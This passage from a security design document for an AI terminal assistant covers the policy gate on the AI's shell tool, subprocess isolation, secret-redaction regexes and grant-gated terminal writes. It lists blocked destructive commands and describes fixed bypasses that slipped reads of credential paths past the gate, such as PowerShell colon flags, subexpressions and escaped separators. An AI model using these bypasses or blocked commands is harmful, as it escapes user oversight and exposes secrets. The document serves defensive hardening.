  closing METADATA / FILE_READERS / TRUSTED_READ / download / redirect
  layers in one place. No-false-positive argument: `:` is illegal in
  Win32 file names, drive letters are single characters, ADS carries a
  file prefix (`name:stream` without a dot is denied as a deliberate
  fail-closed trade-off), and URL forms are meaningless in a path
  context; the Unix flavor is untouched (colons are legal in Unix file
  names). ⑥ PowerShell colon-inline flags `-Flag:value` are synonymous
  with the space / `=` forms — the generic extraction arm previously
  stripped only `=` inlines, so `Get-FileHash -Path:C:\…` /
  `ls -Path:C:\…\.ssh` had the whole token skipped as a plain flag,
  bypassing both the content-oracle gate and the V7 credential-dir gate
  (empirically confirmed). `flag_match_name` now recognizes `:` inlines
  for the scoped pwsh cmdlet bases (get-content / gc / type / format-hex
  / get-filehash / get-childitem / ls / dir / gci) under the Windows
  flavor (only known value-taking / path-valued flags; unknown flags stay
  skipped), aligning with the select-string extractor's three-form
  coverage; Unix commands have no colon-flag semantics and are
  unaffected. TS mirror updated in the same batch.
  PowerShell command names are case-insensitive:
  Windows table entries are stored lowercase, and bases are lowercased before
  lookup (`table_base_key`). 2026-08-24 wrap-up: METADATA gains `Get-Command`
  (the pwsh-correct equivalent of which — `where` is a `Where-Object` alias
  in pwsh and errors at runtime; the explicit `where.exe` form remains in the
  table); `table_base_key`'s Windows normalization additionally **strips a
  trailing `.exe`** (case-insensitive — `where.exe` / `Get-Content.exe` hit
  the same entries as the bare names; **Unix does not strip** — `.exe` is a
  legitimate filename character there). The stripped key is only used for
  allowlist / three-table lookup; it does not change the command actually
  executed, and every allowlist entry is read-only, so there is no
  privilege-escalation surface (see the `table_base_key` comment in policy.rs
  for the assessment).
- **Blacklist / safety dangerous surface**: both platforms take the same
  **global union** (not split by flavor). The policy permanent blacklist gains
  `iex` / `Invoke-Expression`, nested `powershell` / `pwsh` (whole command
  names, covering every form of `-enc` / `-EncodedCommand` base64-concealed
  execution), `cmd /c|/k`, `wsl`, `Get|Set-Clipboard` (aligned with
  `pbpaste`/`pbcopy`). safety DANGEROUS gains `format <drive>:` (anchored to
  the drive letter, avoiding false positives on `git format-patch`),
  `diskpart` / `bcdedit` / `reg add|delete` / `Set-ExecutionPolicy` /
  `Stop|Restart-Computer` / `Clear-Disk` / `Remove-Item -Recurse -Force`
  (aligned with `rm -rf`); OPERATION gains `Stop|Restart-Process`,
  `Stop|Start|Restart-Service`, `Set|Add-Content` / `Out-File`,
  `New|Rename|Move|Copy-Item`.
- **trusted root path normalization** (security invariant, fail-closed):
  `%USERPROFILE%` and `$env:USERPROFILE` expansion (case-insensitive; other
  forms are not expanded and are denied); `\` / `/` are unified to `/`; drive
  letters and whole-path comparison are case-insensitive (NTFS semantics; Unix
  stays sensitive); UNC (`\\server\share`) is always denied; `..` escapes keep
  the post-normalization prefix check; `.kaya-evil`-style prefix confusion
  keeps the "exactly equal OR root + `/`" boundary check; **8.3 short names**
  (`KAYA~1`) cannot be decided by pure string matching — the fallback is
  tightened to "any normalized path segment containing `~` is denied"
  (Windows-only rule; macOS behavior unchanged). The null-device exception is
  per-flavor: Unix `/dev/null` (plus `/dev/zero` / `/dev/urandom` on the input
  side), Windows `NUL` / `$null` — the Windows forms are not merged into Unix
  (`NUL` is a normal filename on Unix; allowing it would let `echo x > NUL`
  write to cwd). All normalization is written as flavor-parameterized pure
  functions, so the Windows cases are fully testable on a macOS host.
- **heredoc / `$(...)` scan assessment**: PowerShell has no heredoc syntax,
  and the existing scan produces **no false positives** on PowerShell command
  strings; `$(` is a subexpression in PowerShell (an execution channel) and
  Layer 0a keeps hard-denying it; **backtick is an escape character in
  PowerShell**, not command substitution — the Windows flavor no longer treats
  backticks as command substitution (otherwise `Write-Output "a`nb"` would be
  a false positive). The missed-detection surface (PowerShell here-strings
  `@"..."@`) is deliberately not patched and is left to the allowlist-miss
  catch-all.
- **PowerShell execution forms are hard-denied wholesale** (2026-08-24 review,
  fail-closed): on the Windows flavor, Layer 0a denies an unquoted `(` at the
  same level as `$(` — `(...)` grouping subexpressions and `@(...)` array
  subexpressions are both legal PowerShell syntax that **evaluates first, then
  becomes an argument** (`Write-Output (Get-Content file)` previously bypassed
  the entire gate). A bare `(` inside double quotes is a literal and is not
  denied (PowerShell double quotes only interpolate `$(` and backticks);
  false-positiving `(Get-Date).Year`-style legal forms is a deliberate
  trade-off — split such commands into separate calls. Same batch: **`\` is a
  path separator in PowerShell, not an escape character** — the two-character
  backslash skip in both the command-substitution scanner and the redirect
  scanner (strip_unquoted_redirects) is disabled on the Windows flavor —
  otherwise the `$(` in `C:\$(Get-Clipboard)` and the `\>` in `Get-Date \>
  out.txt` would be eaten as escape pairs, causing arbitrary-read /
  arbitrary-write fail-open respectively. Since Round 2 the segmenter
  (split_segments) disables the skip as well: `;` / `|` do not require
  surrounding whitespace in PowerShell, and the `\;` / `\|` escape forms in
  `Write-Output x\;Get-Content C:\secret` used to swallow the whole command
  into a single segment (base ∈ METADATA allowed it, and the swallowed reader
  was never scanned); these are now hard-denied too. Unix behavior is
  byte-identical (zsh's `\` escape semantics and the syntax-error nature of
  bare `(...)` are unchanged).
- **The gate is explicitly flavor-parameterized** (2026-08-24 review):
  `check_run_shell_policy` gained a
  `check_run_shell_policy_for(command, ctx, flavor)` thin shell; the entire
  gate (three tables / lookup key / basename / command-substitution and
  redirect scans / trusted read+download / trusted-root normalization) threads
  the flavor through instead of hard-coding `OsFlavor::current()` internally —
  end-to-end regression tests for the Windows branch run directly on a macOS
  host, aligned with the TS mirror matrix.
- **Cmdlet flag forms**: path extraction recognizes PowerShell's three
  flag-assignment forms — `-Path value` (spaced), `-Path:value`
  (colon-inline), `-Path=value` (equals-inline, added 2026-08-24; previously
  the `=` form of `Select-String -Path=C:\secret` was not recognized, leaving
  the path set empty and misjudging the command as stdin-only allow — a
  fail-open, now fixed with a regression matrix). The `-Path=` /
  `-LiteralPath=` values of `Get-Content` / `type` / `Format-Hex` are likewise
  treated as paths and go through trusted_root validation; flags like
  `-Tail=5` whose value is not a path are not misjudged. **Flag prefix
  abbreviations** (`-pa` = `-Path`) are not recognized — they are skipped as
  unknown flags and caught by the no-path determination (Layer 6 deny) /
  allowlist-miss; a known residual risk.
- **scrub safe-name**: the env-var scrub keyword regex (`KEY` / `SECRET` /
  `TOKEN` / `PASSWORD` / …) has had no safe-name allowlist since Round-58 (the
  old deny list was dead code and has been deleted); Windows system variables
  (`USERPROFILE` / `APPDATA` / `PSMODULEPATH` etc.) contain none of those
  keywords and are naturally never redacted — **no new entries needed**.

---

## 6. Gate 3: Execute Isolation

Source: `crates/kaya-core/src/llm/tools/run_shell.rs` (stage 3)

When the AI invokes `run_shell`, Rust **independently** spawns a `zsh -f -c <cmd>`
subprocess:

- `-f` suppresses `~/.zshrc` loading — this is **critical**. Without suppression,
  aliases defined in the user's rc file such as `ls='rm -rf $HOME/.cache'` would be
  expanded, so the policy check sees the literal command name (`ls`) but the
  actually executed command is `rm -rf`.
- **Does not use the user's PTY**. A fully independent subprocess — failures do
  not affect xterm state.
- **8 second default timeout** (`DEFAULT_TIMEOUT_SECS`; user-configurable via
  `run_shell.timeout_secs`; slow-scan commands like `du` / `find` / `grep` get
  a 30s floor, `SLOW_SCAN_MIN_SECS`) + **100KB output cap**. On timeout the
  process is killed.
- **No persistent network state**: Unlike the venv / conda / alias accumulation
  in the user's shell, the AI's subprocess is a clean zsh each time — side
  effects do not pollute the user environment.
- **Subprocess environment = boot capture + Strict-scrubbed snapshot, not bare
  inheritance** (round-70): at app start, an environment is captured via
  `zsh -l -c 'printenv -0'` (Windows: the process env), **each value is scrubbed
  at the most aggressive level** (API keys / PEM / cloud credentials become
  `[REDACTED:…]`) and then injected key by key as KEY=VALUE into the subprocess;
  only keys absent from the snapshot are inherited from kaya's parent process.
  This way a subprocess started from Finder/launchd (minimal env) still sees the
  brew/nvm PATH, while secrets in the user env never enter the subprocess
  verbatim. Since 2026-09-07 the IM channel shares the **very same** snapshot
  with desktop chat (previously the IM side had an empty snapshot and only
  inherited the parent-process env; see §4.6).

> Windows port Phase 1d (2026-08-24): on Windows the subprocess is
> `pwsh/powershell -NoProfile -Command <cmd>` (the argument form is dispatched
> by shell filename via `pty::env::shell_exec_args`) — `-NoProfile` does not
> load `$PROFILE`, the same design intent as `-f`; timeout kills go through the
> `taskkill /PID <pid> /T /F` process tree (Unix uses a killpg process group);
> boot-time environment capture (`capture_user_env`) is skipped wholesale in
> favor of the process env (Windows GUI launches have no launchd-env
> deficiency). The five-gate structure is unchanged. Since W1.3 (2026-08-25),
> a `[Console]::OutputEncoding=UTF8` prelude is injected before `-Command` on
> Windows (injected after the gates, so policy/safety semantics are
> unaffected), and pipe byte decoding gains a GBK fallback (localized output
> of native exes on Chinese systems).

---

## 7. Gate 4: Output Scrub (Credential Redaction)

Source: `crates/kaya-core/src/llm/scrub.rs` + TS mirror `src/lib/scrubber.ts`

### 7.1 Round-54 (2026-06-25) Three-Tier Design

The ~38 secret / PII patterns are divided into three tiers based on "must this
never leak?" (v2.1.10 review R2 added 8 categories against common gitleaks
rules — see the end of the Tier 0 list):

**Tier 0 — Core (runs at every level; Minimal / Balanced / Strict all enable it)**

Core secrets that must never be level-gated — even if the user picks "strict"
(the weakest UI option), API keys / PEM private keys cannot leak. ~36
categories (since v3.0.7 this includes the 8 gitleaks-alignment additions —
see §7.8):

- Provider tokens: AWS (`AKIA[16 chars]` + two prefix forms `AWS_ACCESS_KEY_ID=`
  / `AWS_SECRET_ACCESS_KEY=`) / GitHub PAT (4 sub-types: `ghp_` / `gho_` /
  `github_pat_` / `(ghu|ghs|ghr)_`) / GitLab PAT / Anthropic / OpenAI
  (`sk-proj-`) / DeepSeek / Moonshot (`sk-[32+ chars]`) / Stripe
  (`sk_live_` / `sk_test_`) / Slack / Telegram bot / Tavily
  (`tvly-[A-Za-z0-9_-]{20,}`) / **v2.1.10 review R2 additions (gitleaks
  alignment)**: Slack app-level (`xapp-<digit>-…`) / npm (`npm_` + exactly 36
  chars) / PyPI (`pypi-AgEIcHlwaS5vcmc` fixed prefix + 50+ chars) / SendGrid
  (`SG.` + exactly 22 + 43 chars) / DigitalOcean (`dop_v1_` + exactly 64
  lowercase hex) / Shopify (`shpat_` + exactly 32 hex) / Twilio (`SK` +
  exactly 32 lowercase hex) / three-segment JWT (`eyJ…​.…​.…`, each segment
  ≥8 chars, category `jwt`)
- Generic `api_key=xxx` form (with a fake-key filter: `xxx` / `changeme` /
  `placeholder` etc. are not accidentally matched). **2026-08-20 review C3**:
  an optional quote `['"]?` was added before the value — the old
  `~/.kaya/agent-providers.json` stored `"api_key": "sk-…"` (JSON form; that
  file was superseded by the unified model library on 2026-09-10 and the keys
  themselves moved up into the keychain, but the `.json.migrated` leftover and
  each agent's own config files may still contain JSON-form keys); the old
  `:`-form regex was blocked by the `"` between the `:` and the value, so the
  whole JSON value would leak to the LLM via a trusted-read `cat`. Rust
  `API_KEY_RE` and TS `scrubber.ts` are aligned (TS already had `['"]?`); the
  parity test `scrubs_api_key_json_quoted_value` locks both sides.
- Bearer token: Combined `Authorization: Bearer eyJ...` and bare `eyJ...eyJ...`
  forms under a single category name `bearer-token`. **v2.1.10 review R2**:
  the Rust side gained the bare `eyJ…eyJ…` alternative (previously Rust had
  no such pattern — a bare JWT was only caught segment-by-segment by the
  entropy fallback, and the `.`-separated payload / signature segments could
  leak); three-segment JWTs whose payload does NOT start with `eyJ` are
  covered by the new `jwt` category (identical on both sides)
- URL credentials (http(s)://user:pass@)
- Whole PEM private-key blocks (BEGIN + body + END, 7 type variants)
- DB URL password (`mysql://` / `postgres://` / `mongodb://` / `redis://` /
  `amqp://` / `rabbitmq://` / `sftp://` / `smtp://` carrying user:pass@)
- High-entropy fallback (`\b[A-Za-z0-9+=]{20,}\b` + character-class diversity
  + at least 2 distinct character types + not a PEM block + not natural language)

**Tier 1 — Env (runs at balanced + aggressive)**

- `KEY=value` / `export FOO=bar` pattern (with a deny list for safe keys such as
  `PATH` / `HOME`; only truly sensitive values are redacted)
- Cloud provider keys: GCP (`AIza[35 chars]`) / Azure (`AccountKey=` + 86-88
  base64) / Alibaba (`LTAI[16+ chars]`)

**Tier 2 — PII (only the aggressive level)**

- Email
- Phone (CN `1[3-9]\d{9}` + intl `\+[1-9]\d{6,14}`)
- US SSN (`\d{3}-\d{2}-\d{4}`)
- Credit card (passes Luhn check before being treated as a real card; 16-digit
  hardware UUIDs are not accidentally matched)
- id-cn 中国身份证号 (Chinese national ID: a 17–19 digit run + an 18-digit X/x
  check-digit form, whole-span redaction; round-58 removed the checksum gate,
  round-72 widened to 17–19 digits, 2026-07-20 review fixed the Rust-side
  19-digit leak + the X check digit sharing the span). **Registry order: id-cn
  comes before credit-card** — when the same run passes both the GB-11643 check
  digit and Luhn, it's classified as id-cn; the Rust (`tier2_pii`) and TS
  (`scrubber.ts` registry) orders must match (each side has an intersection
  fixture locking `1101052000010100008`; drift → audit-judge category-mismatch)

### 7.2 Three Strictness Levels — The Naming is Inverted (On Purpose)

| Front-end label | Rust side | Triggers |
|---|---|---|
| `aggressive` (default) | `Strict` | Tier 0 + 1 + 2 |
| `balanced` | `Balanced` | Tier 0 + 1 |
| `strict` | `Minimal` | Tier 0 (no longer just the high-entropy path) |

**high-entropy always runs last (every level)**: before the 2026-07-20 review
fix, Rust ran `scrub_high_entropy` near the **start** of tier0 (ahead of the
specific patterns), the opposite priority of the TS mirror (last registry
entry) — so a 20+ char run containing an ID split categories across the two
sides (Rust `entropy-string` / TS `id-cn`, audit-judge category drift). Now
Rust runs entropy **after** the tier dispatch at every level — specific
patterns (id-cn / provider key etc.) win the category first, entropy is the
fallback, and the two sides align shape-for-shape (regression lock:
`crates/kaya-core/tests/id_cn_entropy_mirror.rs` ↔ `scrubber.test.ts`
"round-2 mirror parity").

**Round-54 Behavior Change (privacy-first)**:

- **Default changed to `aggressive`**: The pre-round-54 `Balanced` default would
  let PII leak, violating the privacy-first positioning. CLI / desktop / unknown-
  string fallback all follow `aggressive`.
- **Core secret patterns now run at every level**: Pre-round-54, `aws-access-key`
  / `private-key` / `bearer-token` / `github-pat-*` / `slack-token` were enabled
  in the Rust `Balanced` level only — at `Minimal` (the user's "strict") they
  would leak. The TS side, meanwhile, ran them at `strict`. The two sides'
  behavior diverged. Round-54 promoted all core secrets to Tier 0, unifying the
  two sides.
- **store v18 hard migration**: Desktop users with persisted `localStorage
  .scrubLevel == "balanced"` / `"strict"` are automatically upgraded to
  `"aggressive"` (the `store.ts` v17→v18 migration body). An explicit
  `scrub_level` written in CLI config.toml is not overwritten — the CLI
  respects explicit configuration and only changes the default.

`scrub.rs::frontend_name_to_scrub_level` is the single source of truth. The
naming is **inverted** because the Rust side uses "strict = block more" as the
baseline, while the front-end UI label "aggressive = block more" reflects the
user's perspective. Both namings are reasonable — only when translated inversely
do they line up. **When changing this mapping pair, update all three places:
README / CLAUDE.md / the `scrub.rs` header comment.**

### 7.3 Round-55 (2026-06-26) Follow-up — TS/Rust Regex Alignment Patches

After round-54 landed, code review found 9 places where TS / Rust patterns were
not aligned. This section lists the patches that strengthen the §7.1 Tier design.
Full spec + tests:
[`docs/superpowers/specs/2026-06-25-scrub-default-aggressive-design.md` §11](./superpowers/specs/2026-06-25-scrub-default-aggressive-design.md).

**Strengthening of §7.1 Tier 0** (all directly security-related):

- **`env-var-secret` (Tier 1) multi-line matching**: The previous regex had no
  `m` flag, so `^` only matched the start of input. Secrets on the 2nd and later
  lines of `printenv` / `env` dumps slipped past entirely. round-55 added the
  `m` flag (TS) / `(?m)` (Rust), so every line goes through the scan + deny list.
  Dumps like `API_KEY=sk_live_xxx\nSECRET_KEY=yyy` are now correctly redacted.
- **`aws-access-key` adds `AWS_SECRET_ACCESS_KEY=` prefix support**: The previous
  TS regex only matched bare `AKIA[16 chars]` or `AWS_ACCESS_KEY_ID=AKIA...`, so
  a real 40-char `AWS_SECRET_ACCESS_KEY=<base64>` (no AKIA prefix) would leak.
  The Rust side has had this since round-7. round-55 added it on the TS side.
- **`deepseek-key` adds `\b` boundary + `_`/`-` characters**: The previous TS
  regex `/sk-[A-Za-z0-9]{32,}/` had no word boundary, so tokens with internal
  `-` would leak. The Rust side has had this since round-7. round-55 added it
  on the TS side.
- **`password-in-url` supports empty usernames**: `redis://:pass@host` (empty
  username, used in Redis without ACLs) was previously missed; now it matches.
- **11 Tier 0 / Tier 1 patterns add `\b` boundaries** (`githubPat*` /
  `gitlabPat` / `anthropicKey` / `stripeLive/Test` / `slackToken` /
  `gcpApiKey` / `alibabaAccessKey`): Tokens wrapped in punctuation (parens /
  markdown fences / HTML tags) were previously mis-categorized; round-55's `\b`
  ensures only true token boundaries match, so the audit-judge's deterministic
  replay no longer reports `category-drift`.
- **`openai-key` narrowed to the `sk-proj-` prefix**: The previous
  `/sk-(proj-)?.../` bucketed bare `sk-` 32+ chars (which are actually deepseek
  shape) under `openai-key`, and audit-judge replay reported `openai-key` vs
  Rust `deepseek-key` drift. round-55 forces the `sk-proj-` prefix to align
  with Rust `OPENAI_PROJ_KEY_RE`. **A real OpenAI legacy `sk-` key falls into
  the deepseek-key bucket** (the secret is still redacted — only the
  classification label differs — this trade-off is explained in the `deepseek-key`
  row of the Pattern 库 table in
  [`docs/superpowers/specs/2026-06-12-llm-secrets-redaction-design.md`](./superpowers/specs/2026-06-12-llm-secrets-redaction-design.md)).
- **`azure-storage-key` adds `/i` flag**: Lowercase `accountkey=` (common in
  `kubectl get secrets -o yaml` output) was previously missed; now it matches.
- **`slack-token` character class drops `o`**: The previous `[aboprs]` included
  `o`, which would match non-existent `xoxo-...` tokens. The Rust side has
  always been `[baprs]`.

**Test strengthening** (11 new tripwires):

- 9 `\b` boundary regression tests: 1 per Tier 0 pattern, locking in "when
  wrapped by punctuation, do not bucket into a specific category; fall through
  to high-entropy fallback".
- 1 `azure-storage-key lowercase` regression test
- 1 `slack-token xoxo-` negative regression test

**Current test coverage** (re-measured 2026-08-04):

- TS: 2457 tests pass (71 spec files)
- Rust: the suite continues to grow by module; see §11.1 for exact counts of
  the privacy-critical modules

(Historical workspace totals are easily affected by new non-privacy tests and
the known parallel PTY flake. This section therefore uses the stable full
`npm test` result and the statically verifiable per-module counts in §11.1 as
the current baseline.)

### 7.4 Key Invariant: Whole-Block PEM Redaction

See §4.3. Rust uses `once_cell::Lazy<Regex>` to compile once, with the 7 type
variants' BEGIN/END pairs as an alternation. CLI / desktop / audit judge all
share the same `ssh_key_regex()` access entry point (2026-06-23 round-7 dedup);
adding a new type requires changing only one place.

**Round-54 addition**: The high-entropy fallback now skips the entire
`-----BEGIN ... KEY-----` block (public + private). Public-key bodies look like
base64 (high-entropy shape) but are meant to be publicly shared; private-key
bodies are already whole-block-redacted by `private-key`, so high-entropy
doesn't need to bite them a second time. `PEM_BLOCK_RE` (present in both the
Rust and TS mirrors) filters out all PEM spans before `looks_like_token`.

### 7.5 Unified Placeholder Format

Both the Rust and TS sides now output `[REDACTED:<category>]` (unified after
2026-06-19), so the LLM knows "what kind of thing was lost" and can keep
reasoning. Pre-2026-06-19, the Rust side was `[<category>]` and the front-end
was `[REDACTED:<category>]`, which caused conversation JSON / debug JSONL / UI
display to be inconsistent — switching to the unified format fixed that.

### 7.6 External API Tools (round-58, 2026-06-29)

`kaya`'s LLM can search the web and fetch pages through Tavily
(`tavily_search` / `tavily_extract` tools). All content returned by Tavily
**defaults to passing through the user's current `scrubLevel` filter** (default
`aggressive` = Tier 0+1+2 all on), to prevent potential API keys / PII /
passwords in external pages from leaking to the LLM.

**Untrusted assumption**: Content returned by Tavily is treated as external
untrusted input. Even after scrubbing, 100% cleanliness is not guaranteed (regexes
cannot catch base64 / encrypted blobs). When the LLM cites such content,
manual verification of key facts is recommended.

### 7.7 terminal_read (read-only terminal output visibility, 2026-08-09)

chat's `terminal_read` tool can list your terminal tabs and read the recent
output of a chosen tab (a per-tab 64 KiB ring buffer, in memory only, never
written to disk; the capture layer strips ANSI control sequences and performs
minimal line-overwrite emulation — `\r` overwrites the current screen row /
`ESC[K` erases to end of line / `\x08` backspaces / soft-wrapped rows are
joined by terminal width — reconstructing echo lines into the contiguous
text a real screen shows, otherwise wrap-redraws would shred secrets such as
card numbers into fragments that evade redaction (2026-09-17); while a
full-screen TUI (vim, AI CLIs, etc.) is running, capture switches to a live
screen snapshot — the built-in terminal emulator (vt100) reconstructs the
screen in memory, so what is read is the current screen text and cursor
position, likewise in memory only and never written to disk, and filtered
through the same scrub pipeline as every tool before reaching the AI).

- **When scrubbing happens**: terminal text is filtered through `scrub_text`
  only when the LLM invokes the tool, before it reaches the LLM — the same
  pipeline and the same privacy level as run_shell / list_dir. The secret
  redaction level you adjust in Settings applies to it the same way.
- **List boundary**: the implicit list is a process snapshot of verified local PTY and foreground identities; the pure desktop entry (`allow_local_agy = true`) marks verified interactive local AGY as `read_only` (no write grant), whereas desktop turns attached to IM mirror or Remote SPA, non-AGY read-only reports, and IM / Remote SPA entries (`allow_local_agy = false`) omit local AGY; non-interactive or unverified AGY, unverified or changing identities, and remote AGY are always omitted. The cwd comes from the identified process, or is unknown if unreadable; terminal history is not a fallback. The list does not report TUI state. Explicit `tab_id` reads via `terminal_read` and deep scrollback reads via `agent_report` enforce the same `allow_local_agy` isolation (when `allow_local_agy = false`, local AGY including unverified forms is rejected with `TargetNotFound`, avoiding collisions with same-named remote tabs; `native_tab_fg_agy_probe` fails closed as `Indeterminate` on real PTYs missing a valid `shell_pid`, live real-PTY `Indeterminate` foreground probes likewise fail closed, and `terminal_list_probe` finishes the remaining bounded ancestor chain or subtree when a node has `started == 0` or missing metadata; pure local desktop AGY remains read-only visible, and Remote SPA session audit reads filter local AGY events via `AuditSessionsSource::read_session`).
- **cwd is not scrubbed**: the tab list shows each visible tab's cwd — process
  metadata, the same category already exposed via run_shell's cwd/trusted_root
  and never scrubbed — but a project directory NAME can itself embed a
  sensitive string; users who keep secrets in directory names should be aware.
- **Inherent limitation**: scrub is pattern-based and cannot stop every
  secret. During highly sensitive terminal work (viewing private keys,
  production credentials, etc.), avoid letting the AI read the terminal, or
  temporarily raise the level to aggressive.
- **Read-only boundary (default)**: by default (before any grant) the AI
  cannot write anything to your terminal; terminal_read has no write
  channel — grant-gated writes are covered in the next section.

**Grant-gated write (2026-08-16, P1; master gate added 2026-08-17)**: the
precondition is the **coding-mode toggle** in the top bar — it is the master
gate for "driving"; while it is off, the `terminal_write` tool is not even
registered and the chat side has no ability to send input to terminal AIs at
all. Once it is on, and after you explicitly allow a tab on the grant card in
the chat, chat's `terminal_write` tool can send input to that tab
running a whitelisted AI CLI. The grant lives in memory, bound to the
(tab, agent process) pair, and expires when the process exits or the tab
closes; an app restart clears all grants. Every grant request and write is
recorded in the local audit log (metadata: tab, agent, pid, byte count,
plus a secret-scrubbed preview of the input, truncated to 200 characters;
key writes record null). On macOS, foreground-process detection relies on `tcgetpgrp` + a `ps`
snapshot, which can precisely tell whether the current foreground
process group is a whitelisted CLI. On Windows (since 2026-08-26) it
uses a sysinfo process snapshot matched against the process subtree of
that tab's shell (`.exe`-suffix normalized; ConPTY has no
foreground-process-group concept, so "a whitelisted CLI exists in the
session's process tree" is the approximation — this also considers
background agents within the same shell subtree writable, a looser
security boundary than macOS). The data never leaves this machine.
R3 hardening (2026-08-31): ① a `text` argument containing terminal control
characters (any C0/C1 other than Tab/LF) is denied with
`[safety:control-chars]` — this blocks post-authorization terminal-control
injection (window-title rewrites / OSC 52 clipboard writes) via the agent's
echo or TUI input parsing; control sequences may only be sent through the
enum-constrained `key` parameter. ② the trailing-newline submit key `\r` is
written 500 ms after the body (a paste-burst guard in kimi-code etc. swallows
a back-to-back CR), and before the `\r` is sent the foreground process and
grant are re-validated to the same standard — if the agent exits within the
500 ms window the write fails closed and the CR never lands in a plain shell.
④ Since 2026-10-08, the grant-approval command `control_grant_respond`
requires a matching pending grant request (an approval with no pending
request is denied outright, an approval matching an existing grant with the
same fingerprint passes idempotently, and deny is not subject to the gate) —
a bare IPC call from inside the WebView can no longer self-authorize out of
thin air.

**Numeric answer write (interaction_answer, 2026-08-16/17)**: the second
"write to terminal" channel besides terminal_write. In coding mode, the
numeric options of a TUI approval menu are delivered along with the event;
typing the menu number into the chat input writes the selected key back to
the TUI. Only single digits 1-9 are accepted; the Rust side writes only after
four fail-closed re-checks all pass (tab liveness re-read under lock /
foreground-process whitelist via driving_roster / menu re-derived from the
latest screen snapshot / option validity). It is not a bypass of
terminal_write and consumes no LLM driving grant — typing a digit is your own
explicit action; the LLM never answers on your behalf.

**Local-agent resume protection (2026-11-09)**: resume writes only the selected agent's built-in command after an explicit click and confirmation; it grants the LLM no new write channel. `shell_input_idle` returns only a boolean, never process arguments, screen content, or credentials to the WebView. Unix compares the PTY foreground process group with the original shell pid and requires the root to be one of `sh/bash/zsh/pwsh/powershell` with no descendants. Windows requires the session shell to exist in the process snapshot with no descendants. Missing authoritative state rejects the operation, and title heuristics are not a security boundary. The confirmation explicitly discloses that unsubmitted input is cancelled with Ctrl+C. Resume writes carry `require_shell_idle` through the existing user-input FIFO, recheck after ticket issuance and while holding the same pane write domain, then wait 500ms after the cancellation write and recheck the process and instance again before sending the command, preventing unsubmitted text from being joined to the resume command. The constraint is not persisted; ordinary input keeps its lock-contention and disconnect semantics, independent manual Ctrl+C retains its recovery authority, and no new storage or egress is introduced.

**Unknown `/command` forwarding (agent_command, 2026-08-18)**: the third
terminal write path. When the chat input is an unknown `/command` and the
current session is bound to an agent, the verbatim text is forwarded to that
agent's terminal input line followed by Enter; the binding is session-scoped
in-memory state (`store.agentTarget`), never written to disk. The backend
`run_agent_command` mirrors interaction_answer's fail-closed re-checks, and
`validate_agent_command_text` rejects control characters (including Unicode
bidi/zero-width characters U+202A-202E / U+2066-2069 / U+200B-200F / U+FEFF —
Trojan Source visual-spoofing surface, R3 hardening) and oversized text;
a successful forward records a user-input audit event (through the input
guard).

**Interaction watch and proactive reports**: the watcher is **read-only**:
it pattern-matches screen snapshots, never injects terminal input, and always
Strict-scrubs excerpts. Explicitly enabling Coding sends local running agent
status and excerpts (including local read-only AGY with read-only and status
metadata, and with no write or interaction-notice entry; Coding read-only reports
involving local AGY run desktop-only with no IM mirror sink, no Remote SPA sink,
and no shared `ConversationStore` / `list_meta` writes, while all non-AGY
Coding reports reusing the shared `ConversationStore` unconditionally pin
`allow_local_agy = false`, whether or not IM / Remote SPA is attached) plus authorized
online remote non-AGY agent status and excerpts to the selected Chat model for
an overview. Idle, completion/error, and waiting-for-decision transitions are
combined into occasional read-only follow-ups;
the model may use `terminal_read` to inspect recent input and output. Both
report input and tool output always use Strict scrubbing, with an isolated
per-turn setting that concurrent requests cannot downgrade. A dedicated
`read_only_report` wire field makes Rust retain only `probe_env`,
`list_dir`, `terminal_read`, `agent_state`, and `agent_report` after the full
tool assembly. Future tools are excluded by default; `run_shell`,
`terminal_write`, all task/schedule/config/Agent mutations, memory writes
(including fallback capture), and nonessential network tools are absent. The
frontend also
rejects schedule/queue/task mutation events belonging to the current
read-only turn by turn identity, so forged events cannot reach the store.
Reports do not consume forwarding bindings or answer menus. They defer while
Chat is busy; capacity released by an ordinary Chat start failure or a valid
external turn finish explicitly re-evaluates pending reports, while a Coding
report's own busy/failed outcome cannot self-trigger. Turning the mode off,
switching conversations, or pressing Stop cancels unsent reports.
Busy/status updates, agent appearance/exit, and card selection do not trigger
model turns. Restoring the saved mode on startup only refreshes local facts.
Authorized online remote non-AGY agents (where the remote peer grants `observe`
or `control` and runs compatible v2) are also included in this read-only
overview and low-frequency `waiting`/`idle` follow-ups; cross-device reads
mandatorily carry `strict_scrub = true` (Strict scrubbing on both remote exit B
and local entry A) while remaining bounded by the remote peer's `peers.json`
admission and the five-tool read-only allowlist above.

**Agent situation injection (2026-09-23, v2.4.0)**: when coding mode is on,
or the current session is bound to an agent, your message may be prefixed
with a `[host] Live agent roster` block (each running agent's
busy/idle/waiting-for-confirmation state, a summary of what it is doing,
permission mode, context usage, pending todo count) that is sent to your selected model along with
that turn; on local desktop, whenever a live interactive local AGY
exists (whether coding mode is on or off) and the turn does not fan out to an IM mirror or Remote SPA, desktop chat (including Codex main chat) injects the local read-only
AGY status block only as an ephemeral per-turn prefix into the desktop LLM request — it is never written into shared `ConversationStore` / `list_meta` and never fanned out via `UserMessageCommitted` to IM mirror or Remote SPA; once an IM mirror or Remote SPA is attached, that ordinary desktop turn disables local AGY situation and tools (`allow_local_agy = false`). The block's content comes entirely
from the watcher event pipeline — it has passed output scrub (gate 4) and
finalization before reaching the registry, at the same trust level as the
binding prefix / excerpt injection above. The live agent state registry
(`agents/state_registry.rs`) is a purely in-memory structure
(`Arc<Mutex<HashMap>>`): never written to disk, holds no secret material;
when a tab closes or an agent exits, the entry is marked exited at the
next watcher reconciliation tick (~2s) and disappears from snapshots and
injection immediately, and exited entries are pruned from memory after 10
minutes. Collaborative situation injection is deduplicated per conversation by content fingerprint
(the fingerprint covers only stable fields — state/excerpt/permission/
context/todo counts — so the ticking "Nm ago" rendering never defeats
dedup; unchanged content is not re-injected within 5 minutes); the
fingerprint table is likewise in-memory only. IM and Remote SPA entries still
keep `include_local_agy = false` (retaining only non-AGY local and authorized
online remote projections) and use the same registry, injection function, and
dedup semantics.
Under Single-Brain Cross-Device Collaboration v2, there are no peer-side LLM
turns; local desktop and IM situation injection merges authorized online remote
non-AGY agent projections from the in-memory `RemoteAgentRegistry` (zero
unauthorized outbound broadcast, strict remote AGY exclusion).

